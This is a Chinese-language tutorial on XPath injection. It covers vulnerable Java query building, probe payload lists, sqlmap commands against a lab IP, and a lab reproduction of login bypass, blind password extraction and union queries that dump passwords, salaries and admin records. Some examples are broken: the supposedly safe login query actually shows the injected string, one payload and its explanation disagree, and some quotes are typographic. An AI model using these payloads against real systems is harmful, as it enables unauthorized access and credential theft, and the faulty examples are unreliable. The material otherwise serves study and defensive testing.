# **(一) 什么是Xpath**

想象一下，你有一个巨大的、结构复杂的文件柜（对应：XML文档），里面存放着所有员工的信息。每个员工的资料都按照统一的格式存放：有一个“员工”文件夹，里面又分“姓名”、“工号”、“部门”、“薪水”等子文件夹。

现在，你想找到“名叫‘张三’的员工他的部门是什么”。XPath就像是一把**万能钥匙**或者一个**智能检索系统**，你可以用一套固定的语法告诉它你的查找需求，它就能直接从文件柜里帮你把信息找出来。

## · 技术定义

> `Xpath`是一门在XML文档中查找信息的语言。它通过“路径表达式”来导航XML文档中的元素和属性，类似于在文件系统中使用路径来定位文件（如 `C:\Users\John\file.txt`）。

## · 示例

> 这是一个保存用户登录信息的XML文件

```xml
<?xml version="1.0" encoding="UTF-8"?>
<users>
  <user>
    <id>1</id>
    <username>alice</username>
    <password>password123</password>
    <account>admin</account>
  </user>
  <user>
    <id>2</id>
    <username>bob</username>
    <password>secret</password>
    <account>user</account>
  </user>
  <user>
    <id>3</id>
    <username>charlie</username>
    <password>letmein</password>
    <account>user</account>
  </user>
</users>
```

> ####  对应的XPath查询示例

```bash
#获取所有用户名: 
//user/username

#获取用户‘alice’的密码: 
//user[username='alice']/password

#统计用户数量: 
count(//user)

#tips：这其实和sql查询非常像
select username from user; -> //user/username
select password from user where username = "alice"; -> //user[username='alice']/password
```

在这些查询中，`//` 表示从任意层级开始查找，`/` 表示直接子节点，`[ ]` 是谓语（用于过滤条件）。

---

# **(二) 什么是XPath注入？**

## · 概念

> `XPath注入`是一种注入攻击。当应用程序使用**用户输入的、未经过滤或转义的数据**来动态构造`XPath`查询语句时，攻击者通过输入精心构造的恶意数据，欺骗应用程序执行非预期的`XPath`查询

`危害`

- **绕过身份验证**
- **非法获取敏感数据**
- **读取整个XML文档内容**

> 它与SQL注入的原理极其相似，只不过攻击的目标是XML数据库而非关系型数据库。

## · 攻击原理

> 设一个登录场景，应用程序的验证逻辑是这样的：
>
> 1. 用户在前端输入用户名和密码。
> 2. 后端代码获取输入，并直接将其拼接到一个XPath查询字符串中。
> 3. 执行该XPath查询，如果返回了节点，说明凭据正确，登录成功。

```java
String username = request.getParameter("username"); // 用户输入： alice
String password = request.getParameter("password"); // 用户输入： password123
// 动态拼接XPath查询
String xpathQuery = "//user[username='" + username + "' and password='" + password + "']";
// 执行xpathQuery，如果找到节点则登录成功
```

> 当用户输入正确的用户名和密码时，构造出的XPath查询是：

```XPath
//user[username='' or '1'='1' and password='anything']
```

> 这个查询是正确且安全的，它会找到Alice这个用户节点。

## · 演示

### 1. 绕过登录

**攻击者输入**：

- 用户名： `' or '1'='1`
- 密码： `anything` (或留空)

> 此时，后端拼接出的XPath查询会变成：

```java
String xpathQuery = "//user[username='" + "' or '1'='1" + "' and password='" + "anything" + "']";
```

> 最终生成的XPath查询是：

```xpath
//user[username='' or '1'='1' and password='anything']
```

**这个查询的含义是**：
查找一个`user`节点，其中满足：

- `username` 为空 **或者** `'1'='1'` 这个永真条件成立。

由于 `'1'='1'` 永远为真，所以这个XPath查询会返回**第一个**（甚至所有）`user`节点。应用程序发现查询结果不为空，便认为登录成功，攻击者就这样绕过了身份验证，以第一个用户`（通常是管理员）`的身份登录了系统。

### 2. 获取敏感数据

> 攻击者可以构造更复杂的查询来提取数据。

**攻击者输入**：

- 用户名： `alice' or 1=1] | //user/password | //user/username[‘x’=’x`
- 密码： `anything`

**拼接后的XPath查询会变得非常混乱**，但其核心思想是利用XPath的`|`（联合操作符）来执行额外的查询。

```xpath
//user[username='alice' or 1=1] | //user/password | //user/username[‘x’=’x' and password='password123']
```

> 虽然结构可能被破坏，但攻击者的意图是让应用程序执行 `//user/password` 这部分查询，从而返回所有用户的密码。

### 3. 盲XPath注入

> 与盲SQL注入类似，当应用程序没有直接错误回显，但行为（如登录成功/失败）有所不同时，可以使用盲注技术。通过构造真/假条件，并根据应用程序的不同响应，像剥洋葱一样一层层地猜解出XML文档的结构和数据，例如猜解管理员密码的每一位字符。

---

# **(三) XPath注入与SQL注入**

| 特性         | SQL注入                    | XPath注入                            |
| :----------- | :------------------------- | :----------------------------------- |
| **目标**     | 关系型数据库               | XML文档/数据库                       |
| **查询语言** | SQL                        | XPath                                |
| **权限模型** | 通常有严格的用户和权限管理 | 通常没有权限概念，直接访问所有数据   |
| **数据结构** | 表、行、列                 | 节点、元素、属性                     |
| **危害**     | 更严重（可执行系统命令等） | 主要危害是数据泄露和越权，但同样致命 |

---

# **(四) XPath注入挖掘方法**

## · 潜在注入点

**输入点检测：**

- 登录表单（用户名/密码字段）
- 搜索功能（用户搜索、产品搜索）
- 数据过滤/排序参数
- API端点参数
- URL参数（GET请求）
- Cookie值
- HTTP头字段

## · 测试Payload库

**基础探测Payload：**

```text
'                 // 单引号测试
"                 // 双引号测试  
]                 // 方括号测试
|                 // 联合操作符测试
*                 // 通配符测试
```

**逻辑测试Payload：**

```text
' or '1'='1      // 永真条件
' and '1'='2     // 永假条件
' or 1=1         // 数学永真
```

**结构测试Payload：**

```text
' or 1=1]        // 提前闭合测试
admin' | //* | ' // 联合查询测试
```

##  · 观察响应特征

**XPath注入的成功迹象：**

- 返回异常多的数据
- 错误信息中包含XPath相关关键词
- 响应时间差异
- 应用程序行为异常

## · 自动化工具辅助

**SQLMap（支持XPath检测，不好用）：**

```bash
# 使用通用检测（SQLMap会自动检测各种注入）
sqlmap -u "http://10.0.0.222/xpath/login.php" --data "username=admin&password=admin123" --level=3 --risk=2
# 指定所有技术（包含XPath检测）
sqlmap -u "http://10.0.0.222/xpath/login.php" --data "username=admin&password=admin123" --technique=BEUSTQ
# 使用专门的XPath检测参数
sqlmap -u "http://10.0.0.222/xpath/login.php" --data "username=admin&password=admin123" --xpath
```

![1762354653259](images/1762354653259.png)

## · 错误信息判断类型

**XPath错误特征：**

```bash
XPathException: Invalid expression
Expected  but found ''
Extra illegal tokens: |
Unclosed bracket
```

**SQL错误特征：**

```bash
SQLSyntaxErrorException: You have an error in your SQL syntax
MySQL: You have an error in your SQL syntax
SQLServer: Incorrect syntax near
Oracle: ORA-00933: SQL command not properly ended
```

**LDAP错误特征：**

```text
LDAPException: Invalid DN syntax
Malformed filter
Unbalanced parentheses
```

---

# **(五) 漏洞复现**

> 简单搭建了一个web应用

![1762345571914](images/1762345571914.png)

![1762345703354](images/1762345703354.png)

## · 身份验证绕过

### 1. 基本绕过

`payload`

```bash
用户名: ' or 1=1 or ''='
密码: anything
# 登录第一个用户，通常为管理员用户
```

`执行的查询`

```bash
//user[username='' or 1=1 or ''='' and password='']
```

![1762346715199](images/1762346715199.png)

> 第一部分：`'`

- **作用**：闭合原始查询中的前一个单引号
- **原始查询**：`//user[username='INPUT' and password='INPUT']`
- **插入后**：`//user[username='' or 1=1 or ''='' and password='INPUT']`

> 第二部分：`or 1=1`

- **作用**：添加永真条件
- `1=1` 永远为真
- 由于`or`操作符，只要任一条件为真，整个条件就为真

> 第三部分：`or ''=''`

- **作用**：另一个永真条件和结构完整性
- `''=''`（空字符串等于空字符串）永远为真
- 确保整个表达式语法正确

### 2. 注释掉密码检查

`payload`

```xpath
admin' or 1=1] | //user | //user[username='sb
```

`执行的查询`

```xpath
//user[username='admin' or 1=1] | //user | //user[username='sb' and password='']
```

![1762346951566](images/1762346951566.png)

> 为什么这能"注释掉"密码检查？

`原始查询`

```xpath
//user[username='INPUT_USERNAME' and password='INPUT_PASSWORD']
```

`替换后`

```xpath
//user[username='admin' or 1=1] | //user | //user[username='test' and password='INPUT_PASSWORD']
```

`XPath的"模拟注释"`

```xpath
//user[username='admin' or 1=1] | //user | //user[username='test' AND 被孤立的原始条件]
```

- 通过**提前闭合+联合查询**来使原始条件失效
- 不是真正的注释，而是让原始条件变得无关紧要`(有点类似LDAP注入，贪婪匹配，把原生过滤器挤出去)`

![1762353463779](images/1762353463779.png)

> **应该闭合的位置**：在所有条件结束后
>
> **实际闭合的位置**：在密码条件开始前
>
> **效果**：密码检查条件被排除在第一个查询之外
>
> ```bash
> 原始位置：//user[......(完整的条件)......]
> 攻击位置：//user[username='admin' or 1=1] ← 在这里提前闭合了！
> ```
>
> ```xpath
> #查询语法的破坏与重建
> // 原始结构（完整）-> [条件A and 条件B]
> // 攻击后的结构（被破坏）-> [条件A'] | 新查询 | [条件B的残骸]
> ```

## · 盲注攻击

`无回显情况下的数据提取`

### 1. 判断用户数量

```sql
用户名: ' and count(//user) > 3 or '1'='1
密码: 任意
```

> **技巧**：通过响应变化判断条件真假。

### 2. 判断管理员密码长度

```sql
用户名: admin' and string-length(password) = 8 or '1'='1
密码: 任意
```

> **原理**：通过密码长度验证猜测密码结构。

### 3. 逐字符提取密码

```sql
# 猜测第一个字符
用户名: admin' and substring(password,1,1)='a' or '1'='1
密码: 任意

# 猜测第二个字符  
用户名: admin' and substring(password,2,1)='d' or '1'='1
密码: 任意
```

> **原理**：使用`substring()`函数逐个字符猜解。

## · 读取敏感信息

### 1. 提取所有密码

```xpath
' ] | //user/password | //user[username='
```

> 效果: 返回所有用户的密码字段

### 2. 提取薪资信息

```xpath
' ] | //user/salary | //user[username='
```

> 效果: 返回薪资数据

### 3. 提取管理员信息

```xpath
admin' ] | //user[role='administrator'] | //user[username='
```

> 效果: 返回管理员完整信息

### 4. 多字段联合提取

```xpath
' ] | //user/username | //user/password | //user/email | //user[username='
```

> 效果: 同时提取用户名、密码、邮箱

